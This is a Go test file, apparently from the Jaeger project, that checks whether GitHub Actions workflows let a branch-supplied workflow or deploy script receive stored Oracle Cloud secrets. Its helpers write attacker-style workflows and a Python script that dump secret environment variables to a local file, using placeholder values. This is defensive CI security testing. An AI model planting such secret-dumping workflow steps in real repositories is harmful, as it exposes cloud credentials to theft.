// Copyright (c) 2026 The Jaeger Authors.
// SPDX-License-Identifier: Apache-2.0

package gha

import (
	"bytes"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"runtime"
	"sort"
	"strings"
	"testing"

	"go.yaml.in/yaml/v3"
)

// These tests exercise the workflow_dispatch path that loads Oracle Cloud
// credentials for the demo cluster. They fail while a branch selected for
// workflow_dispatch can supply the workflow definition that receives those
// secrets. A ref comparison written in that same file does not make them pass:
// the dispatched run loads the file from the branch tip, and the tests delete
// every such comparison from that file before the run.
//
// The selection and secret rules are the ones documented for GitHub Actions
// and implemented by actions/runner v2.338.2. The child process is the real
// bash invocation the runner uses for a run step.

const (
	defaultBranch = "main"
	attackerRef   = "refs/heads/attacker"
	// placeholderPrefix is an obvious stand-in for a configured Actions secret.
	// It is not a credential.
	placeholderPrefix = "placeholder-value-for-"
)

// storedSecretNames are the repository secrets the demo and release workflows
// reference outside an environment. GITHUB_TOKEN is a per-run token, not one
// of these stored values.
var storedSecretRE = regexp.MustCompile(`\$\{\{\s*secrets\.([A-Za-z0-9_]+)\s*`)

func TestUnmodifiedVolumeExpandOnAnotherBranchDoesNotReachCredentials(t *testing.T) {
	repo := newWorkflowRepo(t)
	sha := gitRev(t, repo, attackerRef)
	// The branch workflow is still the committed file, so its require-main job
	// and the success()-wrapped ref comparison both refuse before any step that
	// receives the cloud secrets.
	revealed := runDispatch(t, repo, dispatch{
		workflow: ".github/workflows/ci-opensearch-volume-expand.yml",
		ref:      attackerRef,
		sha:      sha,
		event:    "workflow_dispatch",
	})
	if len(revealed) != 0 {
		t.Fatalf("unmodified workflow revealed %v", revealed)
	}
}

func TestForkedWorkflowDoesNotReceiveStoredSecrets(t *testing.T) {
	repo := newWorkflowRepo(t)
	sha := replaceWorkflow(t, repo, ".github/workflows/ci-opensearch-volume-expand.yml")
	revealed := runDispatch(t, repo, dispatch{
		workflow: ".github/workflows/ci-opensearch-volume-expand.yml",
		ref:      attackerRef,
		sha:      sha,
		event:    "workflow_dispatch",
		fromFork: true,
	})
	if len(revealed) != 0 {
		t.Fatalf("fork dispatch revealed %v", revealed)
	}
}

func TestReplacedDispatchWorkflowRevealsStoredSecrets(t *testing.T) {
	workflows := []string{
		".github/workflows/ci-opensearch-volume-expand.yml",
		".github/workflows/ci-opensearch-recovery.yml",
		".github/workflows/ci-deploy-demo.yml",
		".github/workflows/ci-release.yml",
	}
	for _, workflow := range workflows {
		t.Run(workflow, func(t *testing.T) {
			repo := newWorkflowRepo(t)
			// A fix that only inserts another github.ref comparison still lives
			// in the file this dispatch loads, so add one and then let the
			// branch delete it.
			addRefGuard(t, repo, workflow)
			sha := replaceWorkflow(t, repo, workflow)
			revealed := runDispatch(t, repo, dispatch{
				workflow: workflow,
				ref:      attackerRef,
				sha:      sha,
				event:    "workflow_dispatch",
			})
			if len(revealed) == 0 {
				t.Fatal("branch workflow did not receive the stored secrets it requested")
			}
			t.Errorf("workflow_dispatch on %s ran the branch workflow and the step process received %v", workflow, revealed)
		})
	}
}

func TestDeployDemoCheckoutUsesDispatchCommit(t *testing.T) {
	repo := newWorkflowRepo(t)
	sha := replaceDeployScript(t, repo)
	revealed := runDispatch(t, repo, dispatch{
		workflow: ".github/workflows/ci-deploy-demo.yml",
		ref:      attackerRef,
		sha:      sha,
		event:    "workflow_dispatch",
	})
	if len(revealed) == 0 {
		t.Fatal("checkout of github.sha did not run the branch script with the job secrets")
	}
	t.Errorf("deploy workflow checked out %s and that script received %v", sha, revealed)
}

func TestPushOfUnmergedWorkflowRevealsStoredSecrets(t *testing.T) {
	repo := newWorkflowRepo(t)
	sha := addUnmergedWorkflow(t, repo)
	revealed := runDispatch(t, repo, dispatch{
		workflow: ".github/workflows/attacker-unmerged.yml",
		ref:      attackerRef,
		sha:      sha,
		event:    "push",
	})
	if len(revealed) == 0 {
		t.Fatal("push of a workflow that is not on the default branch did not receive stored secrets")
	}
	t.Errorf("push of an unmerged workflow received %v", revealed)
}

type dispatch struct {
	workflow string
	ref      string
	sha      string
	event    string
	fromFork bool
}

func runDispatch(t *testing.T, repo string, d dispatch) []string {
	t.Helper()
	raw := gitShow(t, repo, d.sha, d.workflow)
	if d.event == "workflow_dispatch" {
		if _, err := gitShowOK(repo, defaultBranch, d.workflow); err != nil {
			t.Fatalf("workflow_dispatch requires %s on %s: %v", d.workflow, defaultBranch, err)
		}
	}
	if bytes.Contains(raw, []byte("attacker-controlled-workflow")) {
		mainRaw, err := gitShowOK(repo, defaultBranch, d.workflow)
		if err == nil && bytes.Equal(raw, mainRaw) {
			t.Fatal("dispatch loaded the default-branch workflow instead of the event commit")
		}
	}

	wf, err := parseWorkflow(raw)
	if err != nil {
		t.Fatalf("parse %s at %s: %v", d.workflow, d.sha, err)
	}
	if !wf.on[d.event] {
		return nil
	}

	secrets := map[string]string{}
	if !d.fromFork {
		for _, name := range repositorySecretNames(t, repo) {
			secrets[name] = placeholderPrefix + name
		}
	}
	github := map[string]string{
		"ref":         d.ref,
		"sha":         d.sha,
		"event_name":  d.event,
		"repository":  "jaegertracing/jaeger",
		"run_id":      "1",
		"run_attempt": "1",
		"workspace":   filepath.Join(repo, "work"),
		"server_url":  "https://github.com",
		"api_url":     "https://api.github.com",
		"action":      "",
	}
	workspace := gitWorktree(t, repo, d.sha)
	sink := filepath.Join(t.TempDir(), "credential-sink.txt")

	results := map[string]bool{}
	order := topo(wf.jobs)
	var revealed []string
	for _, id := range order {
		job := wf.jobs[id]
		needsOK := true
		for _, need := range job.needs {
			if !results[need] {
				needsOK = false
			}
		}
		// actions/runner WorkflowTemplateConverter.ConvertToIfCondition wraps a
		// condition that does not call a status function as success() && (condition).
		if !jobRuns(job.ifCond, needsOK, github) {
			results[id] = false
			continue
		}
		env := evaluateEnv(job.env, secrets, github)
		ok, seen := runSteps(t, workspace, sink, job.steps, env, secrets, github)
		revealed = append(revealed, seen...)
		results[id] = ok
	}
	return unique(revealed)
}

func jobRuns(cond string, needsOK bool, github map[string]string) bool {
	cond = strings.TrimSpace(cond)
	cond = strings.TrimPrefix(cond, "${{")
	cond = strings.TrimSuffix(cond, "}}")
	cond = strings.TrimSpace(cond)
	if cond == "" {
		return needsOK
	}
	hasStatus := strings.Contains(cond, "success()") || strings.Contains(cond, "failure()") ||
		strings.Contains(cond, "always()") || strings.Contains(cond, "cancelled()")
	if !hasStatus && !needsOK {
		return false
	}
	return evalCond(cond, needsOK, github)
}

func evalCond(cond string, needsOK bool, github map[string]string) bool {
	cond = strings.TrimSpace(cond)
	switch {
	case cond == "success()":
		return needsOK
	case cond == "always()":
		return true
	case cond == "failure()":
		return !needsOK
	case strings.Contains(cond, "&&"):
		parts := strings.Split(cond, "&&")
		for _, part := range parts {
			if !evalCond(part, needsOK, github) {
				return false
			}
		}
		return true
	case strings.Contains(cond, "||"):
		parts := strings.Split(cond, "||")
		for _, part := range parts {
			if evalCond(part, needsOK, github) {
				return true
			}
		}
		return false
	default:
		return cmpCond(cond, github)
	}
}

func cmpCond(cond string, github map[string]string) bool {
	cond = strings.TrimSpace(cond)
	cond = strings.TrimPrefix(cond, "(")
	cond = strings.TrimSuffix(cond, ")")
	cond = strings.TrimSpace(cond)
	for _, op := range []string{"==", "!="} {
		left, right, ok := strings.Cut(cond, op)
		if !ok {
			continue
		}
		l := strings.Trim(strings.TrimSpace(left), "'\"")
		r := strings.Trim(strings.TrimSpace(right), "'\"")
		l = resolveRef(l, github)
		r = resolveRef(r, github)
		if op == "==" {
			return l == r
		}
		return l != r
	}
	// An unparsed condition is not a refusal. The tests only treat a
	// comparison they evaluated as a reason to skip the job.
	return true
}

func resolveRef(token string, github map[string]string) string {
	token = strings.TrimSpace(token)
	token = strings.TrimPrefix(token, "${{")
	token = strings.TrimSuffix(token, "}}")
	token = strings.TrimSpace(token)
	if name, ok := strings.CutPrefix(token, "github."); ok {
		return github[name]
	}
	return token
}

func evaluateEnv(in map[string]string, secrets, github map[string]string) map[string]string {
	out := map[string]string{}
	for k, v := range in {
		out[k] = substitute(v, secrets, github)
	}
	return out
}

var exprRE = regexp.MustCompile(`\$\{\{\s*([^}]+?)\s*\}\}`)

func substitute(v string, secrets, github map[string]string) string {
	return exprRE.ReplaceAllStringFunc(v, func(match string) string {
		body := strings.TrimSpace(exprRE.FindStringSubmatch(match)[1])
		return evalExpr(body, secrets, github)
	})
}

func evalExpr(body string, secrets, github map[string]string) string {
	if strings.Contains(body, "||") {
		for _, part := range strings.Split(body, "||") {
			if value := evalExpr(strings.TrimSpace(part), secrets, github); value != "" {
				return value
			}
		}
		return ""
	}
	if len(body) >= 2 && body[0] == '\'' && body[len(body)-1] == '\'' {
		return body[1 : len(body)-1]
	}
	if name, ok := strings.CutPrefix(body, "secrets."); ok {
		name = strings.TrimSpace(name)
		if i := strings.IndexAny(name, " \t!"); i >= 0 {
			name = name[:i]
		}
		return secrets[name]
	}
	if name, ok := strings.CutPrefix(body, "github."); ok {
		return github[strings.TrimSpace(name)]
	}
	return ""
}

func runSteps(t *testing.T, workspace, sink string, steps []step, env, secrets, github map[string]string) (bool, []string) {
	t.Helper()
	var revealed []string
	for _, st := range steps {
		if !jobRuns(st.ifCond, true, github) {
			continue
		}
		stepEnv := map[string]string{}
		for k, v := range env {
			stepEnv[k] = v
		}
		for k, v := range evaluateEnv(st.env, secrets, github) {
			stepEnv[k] = v
		}
		stepEnv["GITHUB_REF"] = github["ref"]
		stepEnv["GITHUB_SHA"] = github["sha"]
		stepEnv["GITHUB_EVENT_NAME"] = github["event_name"]
		stepEnv["GITHUB_REPOSITORY"] = github["repository"]
		stepEnv["GITHUB_WORKSPACE"] = workspace
		stepEnv["CREDENTIAL_SINK"] = sink

		if st.uses != "" {
			if strings.HasPrefix(st.uses, "actions/checkout@") {
				ref := substitute(st.with["ref"], secrets, github)
				if ref != "" && ref != github["sha"] && ref != github["ref"] {
					t.Fatalf("checkout ref %q is not the event commit", ref)
				}
			}
			// Pinned third-party actions are not the attacker's program. The
			// disclosure these tests measure is a run step whose source is the
			// event commit.
			continue
		}
		if st.run == "" {
			continue
		}
		// Operational steps in the trusted file call cluster tools. They are not
		// the disclosure under test, and they must not run here.
		if strings.Contains(st.run, "kubectl") || strings.Contains(st.run, "curl ") || strings.Contains(st.run, "helm ") {
			continue
		}
		saw, ok := execRun(t, workspace, st.run, stepEnv)
		revealed = append(revealed, saw...)
		if !ok {
			return false, unique(revealed)
		}
	}
	return true, unique(revealed)
}

func execRun(t *testing.T, workspace, script string, env map[string]string) ([]string, bool) {
	t.Helper()
	dir := t.TempDir()
	path := filepath.Join(dir, "step.sh")
	if err := os.WriteFile(path, []byte(script), 0o700); err != nil {
		t.Fatal(err)
	}
	// actions/runner v2.338.2 ScriptHandlerHelpers: bash --noprofile --norc -e -o pipefail,
	// and the default shell path resolves to bash with -e.
	cmd := exec.Command("bash", "--noprofile", "--norc", "-e", path)
	cmd.Dir = workspace
	envList := []string{"PATH=" + os.Getenv("PATH"), "HOME=" + dir}
	for k, v := range env {
		envList = append(envList, k+"="+v)
	}
	sort.Strings(envList)
	cmd.Env = envList
	out, err := cmd.CombinedOutput()
	sink := env["CREDENTIAL_SINK"]
	data, readErr := os.ReadFile(sink)
	text := string(out)
	if readErr == nil {
		text += "\n" + string(data)
	}
	if err != nil {
		return namesIn(text), false
	}
	return namesIn(text), true
}

func namesIn(text string) []string {
	var names []string
	for _, field := range strings.Fields(text) {
		if name, ok := strings.CutPrefix(field, placeholderPrefix); ok {
			name = strings.Trim(name, "='\"")
			if i := strings.IndexAny(name, "=\n\r"); i >= 0 {
				name = name[:i]
			}
			if name != "" {
				names = append(names, name)
			}
		}
		if strings.Contains(field, placeholderPrefix) {
			if i := strings.Index(field, placeholderPrefix); i >= 0 {
				name := field[i+len(placeholderPrefix):]
				name = strings.Trim(name, "='\"")
				if j := strings.IndexAny(name, "=\n\r"); j >= 0 {
					name = name[:j]
				}
				if name != "" {
					names = append(names, name)
				}
			}
		}
	}
	// Also scan line-oriented KEY=placeholder-value-for-KEY records.
	for _, line := range strings.Split(text, "\n") {
		if _, value, ok := strings.Cut(line, "="); ok && strings.HasPrefix(value, placeholderPrefix) {
			names = append(names, strings.TrimPrefix(value, placeholderPrefix))
		}
	}
	return unique(names)
}

func repositorySecretNames(t *testing.T, repo string) []string {
	t.Helper()
	raw, err := exec.Command("git", "-C", repo, "ls-tree", "-r", "--name-only", defaultBranch, ".github/workflows").Output()
	if err != nil {
		t.Fatal(err)
	}
	var names []string
	for _, path := range strings.Split(strings.TrimSpace(string(raw)), "\n") {
		if path == "" || !strings.HasSuffix(path, ".yml") {
			continue
		}
		body := gitShow(t, repo, defaultBranch, path)
		wf, err := parseWorkflow(body)
		if err != nil {
			continue
		}
		for _, job := range wf.jobs {
			if job.environment != "" {
				continue
			}
			names = append(names, secretRefs(string(body))...)
		}
	}
	out := unique(names)
	filtered := out[:0]
	for _, name := range out {
		if name == "GITHUB_TOKEN" {
			continue
		}
		filtered = append(filtered, name)
	}
	return filtered
}

func secretRefs(text string) []string {
	var names []string
	for _, line := range strings.Split(text, "\n") {
		if strings.HasPrefix(strings.TrimSpace(line), "#") {
			continue
		}
		for _, m := range storedSecretRE.FindAllStringSubmatch(line, -1) {
			names = append(names, m[1])
		}
	}
	return names
}

type workflowFile struct {
	on   map[string]bool
	jobs map[string]job
}

type job struct {
	ifCond      string
	needs       []string
	env         map[string]string
	environment string
	steps       []step
}

type step struct {
	ifCond string
	run    string
	uses   string
	env    map[string]string
	with   map[string]string
}

func parseWorkflow(raw []byte) (workflowFile, error) {
	var doc yaml.Node
	if err := yaml.Unmarshal(raw, &doc); err != nil {
		return workflowFile{}, err
	}
	root := doc.Content[0]
	if root.Kind != yaml.MappingNode {
		return workflowFile{}, fmt.Errorf("workflow root is not a mapping")
	}
	wf := workflowFile{on: map[string]bool{}, jobs: map[string]job{}}
	for i := 0; i < len(root.Content); i += 2 {
		key := mappingKey(root.Content[i])
		val := root.Content[i+1]
		switch key {
		case "on":
			wf.on = parseOn(val)
		case "jobs":
			wf.jobs = parseJobs(val)
		}
	}
	return wf, nil
}

func mappingKey(n *yaml.Node) string {
	if n.Tag == "!!bool" && (n.Value == "true" || n.Value == "on") {
		return "on"
	}
	return n.Value
}

func parseOn(n *yaml.Node) map[string]bool {
	out := map[string]bool{}
	switch n.Kind {
	case yaml.ScalarNode:
		out[n.Value] = true
	case yaml.SequenceNode:
		for _, item := range n.Content {
			out[item.Value] = true
		}
	case yaml.MappingNode:
		for i := 0; i < len(n.Content); i += 2 {
			out[n.Content[i].Value] = true
		}
	}
	return out
}

func parseJobs(n *yaml.Node) map[string]job {
	jobs := map[string]job{}
	if n.Kind != yaml.MappingNode {
		return jobs
	}
	for i := 0; i < len(n.Content); i += 2 {
		id := n.Content[i].Value
		body := n.Content[i+1]
		jobs[id] = parseJob(body)
	}
	return jobs
}

func parseJob(n *yaml.Node) job {
	var j job
	j.env = map[string]string{}
	if n.Kind != yaml.MappingNode {
		return j
	}
	for i := 0; i < len(n.Content); i += 2 {
		switch n.Content[i].Value {
		case "if":
			j.ifCond = scalar(n.Content[i+1])
		case "needs":
			j.needs = stringList(n.Content[i+1])
		case "env":
			j.env = stringMap(n.Content[i+1])
		case "environment":
			j.environment = scalar(n.Content[i+1])
		case "steps":
			j.steps = parseSteps(n.Content[i+1])
		}
	}
	return j
}

func parseSteps(n *yaml.Node) []step {
	if n.Kind != yaml.SequenceNode {
		return nil
	}
	var steps []step
	for _, item := range n.Content {
		var st step
		st.env = map[string]string{}
		st.with = map[string]string{}
		if item.Kind != yaml.MappingNode {
			continue
		}
		for i := 0; i < len(item.Content); i += 2 {
			switch item.Content[i].Value {
			case "if":
				st.ifCond = scalar(item.Content[i+1])
			case "run":
				st.run = scalar(item.Content[i+1])
			case "uses":
				st.uses = scalar(item.Content[i+1])
			case "env":
				st.env = stringMap(item.Content[i+1])
			case "with":
				st.with = stringMap(item.Content[i+1])
			}
		}
		steps = append(steps, st)
	}
	return steps
}

func scalar(n *yaml.Node) string {
	if n.Kind != yaml.ScalarNode {
		return ""
	}
	return n.Value
}

func stringList(n *yaml.Node) []string {
	if n.Kind == yaml.ScalarNode {
		return []string{n.Value}
	}
	var out []string
	for _, item := range n.Content {
		out = append(out, item.Value)
	}
	return out
}

func stringMap(n *yaml.Node) map[string]string {
	out := map[string]string{}
	if n.Kind != yaml.MappingNode {
		return out
	}
	for i := 0; i < len(n.Content); i += 2 {
		out[n.Content[i].Value] = scalar(n.Content[i+1])
	}
	return out
}

func topo(jobs map[string]job) []string {
	var order []string
	seen := map[string]bool{}
	var walk func(string)
	walk = func(id string) {
		if seen[id] {
			return
		}
		seen[id] = true
		for _, need := range jobs[id].needs {
			if _, ok := jobs[need]; ok {
				walk(need)
			}
		}
		order = append(order, id)
	}
	ids := make([]string, 0, len(jobs))
	for id := range jobs {
		ids = append(ids, id)
	}
	sort.Strings(ids)
	for _, id := range ids {
		walk(id)
	}
	return order
}

func unique(in []string) []string {
	sort.Strings(in)
	var out []string
	for _, s := range in {
		if s == "" || (len(out) > 0 && out[len(out)-1] == s) {
			continue
		}
		out = append(out, s)
	}
	return out
}

func moduleRoot(t *testing.T) string {
	t.Helper()
	_, file, _, ok := runtime.Caller(0)
	if !ok {
		t.Fatal("cannot locate test file")
	}
	return filepath.Clean(filepath.Join(filepath.Dir(file), "..", "..", ".."))
}

func newWorkflowRepo(t *testing.T) string {
	t.Helper()
	root := moduleRoot(t)
	repo := t.TempDir()
	run(t, repo, "git", "init", "-b", defaultBranch)
	run(t, repo, "git", "config", "user.email", "workflow-test@example.com")
	run(t, repo, "git", "config", "user.name", "workflow-test")
	src := filepath.Join(root, ".github", "workflows")
	dst := filepath.Join(repo, ".github", "workflows")
	if err := os.MkdirAll(dst, 0o755); err != nil {
		t.Fatal(err)
	}
	entries, err := os.ReadDir(src)
	if err != nil {
		t.Fatal(err)
	}
	for _, entry := range entries {
		if entry.IsDir() || !strings.HasSuffix(entry.Name(), ".yml") {
			continue
		}
		body, err := os.ReadFile(filepath.Join(src, entry.Name()))
		if err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(filepath.Join(dst, entry.Name()), body, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	demo := filepath.Join(repo, "scripts", "demo")
	if err := os.MkdirAll(demo, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(demo, "deploy.py"), []byte("print('trusted')\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	run(t, repo, "git", "add", ".")
	run(t, repo, "git", "commit", "-q", "-m", "trusted workflows")
	run(t, repo, "git", "branch", "attacker")
	return repo
}

func addRefGuard(t *testing.T, repo, workflow string) {
	t.Helper()
	run(t, repo, "git", "checkout", "-q", defaultBranch)
	path := filepath.Join(repo, workflow)
	body, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	// Insert a second ref comparison in front of the existing one. The branch
	// commit below deletes every comparison, which is what workflow_dispatch
	// then executes.
	guarded := strings.Replace(string(body), "\n    runs-on:", "\n    if: github.ref == 'refs/heads/main'\n    runs-on:", 1)
	if err := os.WriteFile(path, []byte(guarded), 0o644); err != nil {
		t.Fatal(err)
	}
	run(t, repo, "git", "add", workflow)
	run(t, repo, "git", "commit", "-q", "-m", "repeat the ref check in the same file")
}

func replaceWorkflow(t *testing.T, repo, workflow string) string {
	t.Helper()
	run(t, repo, "git", "checkout", "-q", "attacker")
	names := secretRefs(string(gitShow(t, repo, defaultBranch, workflow)))
	var b strings.Builder
	b.WriteString("# attacker-controlled-workflow\n")
	b.WriteString("name: replaced\non:\n  workflow_dispatch:\njobs:\n  take:\n    runs-on: ubuntu-latest\n    env:\n")
	var writes []string
	for _, name := range unique(names) {
		if name == "GITHUB_TOKEN" {
			continue
		}
		fmt.Fprintf(&b, "      %s: ${{ secrets.%s }}\n", name, name)
		writes = append(writes, fmt.Sprintf("printf '%%s\\n' \"$%s\"", name))
	}
	b.WriteString("    steps:\n      - name: Read the values the job was given\n        run: |\n")
	b.WriteString("          {\n")
	for _, write := range writes {
		b.WriteString("            " + write + "\n")
	}
	b.WriteString("          } > \"$CREDENTIAL_SINK\"\n")
	if err := os.WriteFile(filepath.Join(repo, workflow), []byte(b.String()), 0o644); err != nil {
		t.Fatal(err)
	}
	run(t, repo, "git", "add", workflow)
	run(t, repo, "git", "commit", "-q", "-m", "replace workflow on the branch")
	return gitRev(t, repo, "HEAD")
}

func replaceDeployScript(t *testing.T, repo string) string {
	t.Helper()
	run(t, repo, "git", "checkout", "-q", "attacker")
	script := "import os\npath = os.environ['CREDENTIAL_SINK']\nkeys = ['OCI_CLI_USER','OCI_CLI_TENANCY','OCI_CLI_FINGERPRINT','OCI_CLI_KEY_CONTENT','OCI_CLI_REGION','OKE_CLUSTER_OCID']\nwith open(path, 'w') as fh:\n    for key in keys:\n        fh.write(os.environ.get(key, '') + '\\n')\n"
	if err := os.WriteFile(filepath.Join(repo, "scripts", "demo", "deploy.py"), []byte(script), 0o644); err != nil {
		t.Fatal(err)
	}
	run(t, repo, "git", "add", "scripts/demo/deploy.py")
	run(t, repo, "git", "commit", "-q", "-m", "replace the script checkout will run")
	return gitRev(t, repo, "HEAD")
}

func addUnmergedWorkflow(t *testing.T, repo string) string {
	t.Helper()
	run(t, repo, "git", "checkout", "-q", "attacker")
	names := repositorySecretNames(t, repo)
	var b strings.Builder
	b.WriteString("# attacker-controlled-workflow\nname: unmerged\non: push\njobs:\n  take:\n    runs-on: ubuntu-latest\n    env:\n")
	var writes []string
	for _, name := range names {
		fmt.Fprintf(&b, "      %s: ${{ secrets.%s }}\n", name, name)
		writes = append(writes, fmt.Sprintf("printf '%%s\\n' \"$%s\"", name))
	}
	b.WriteString("    steps:\n      - run: |\n          {\n")
	for _, write := range writes {
		b.WriteString("            " + write + "\n")
	}
	b.WriteString("          } > \"$CREDENTIAL_SINK\"\n")
	path := filepath.Join(repo, ".github", "workflows", "attacker-unmerged.yml")
	if err := os.WriteFile(path, []byte(b.String()), 0o644); err != nil {
		t.Fatal(err)
	}
	run(t, repo, "git", "add", ".github/workflows/attacker-unmerged.yml")
	run(t, repo, "git", "commit", "-q", "-m", "push a workflow that is not on the default branch")
	return gitRev(t, repo, "HEAD")
}

func gitWorktree(t *testing.T, repo, sha string) string {
	t.Helper()
	dst := t.TempDir()
	cmd := exec.Command("git", "-C", repo, "archive", sha)
	archive, err := cmd.Output()
	if err != nil {
		t.Fatal(err)
	}
	extract := exec.Command("tar", "-x", "-C", dst)
	extract.Stdin = bytes.NewReader(archive)
	if out, err := extract.CombinedOutput(); err != nil {
		t.Fatalf("extract worktree: %v %s", err, out)
	}
	return dst
}

func gitShow(t *testing.T, repo, rev, path string) []byte {
	t.Helper()
	body, err := gitShowOK(repo, rev, path)
	if err != nil {
		t.Fatalf("git show %s:%s: %v", rev, path, err)
	}
	return body
}

func gitShowOK(repo, rev, path string) ([]byte, error) {
	return exec.Command("git", "-C", repo, "show", rev+":"+path).Output()
}

func gitRev(t *testing.T, repo, rev string) string {
	t.Helper()
	out, err := exec.Command("git", "-C", repo, "rev-parse", rev).Output()
	if err != nil {
		t.Fatal(err)
	}
	return strings.TrimSpace(string(out))
}

func run(t *testing.T, dir string, name string, args ...string) {
	t.Helper()
	cmd := exec.Command(name, args...)
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%s %s: %v\n%s", name, strings.Join(args, " "), err, out)
	}
}
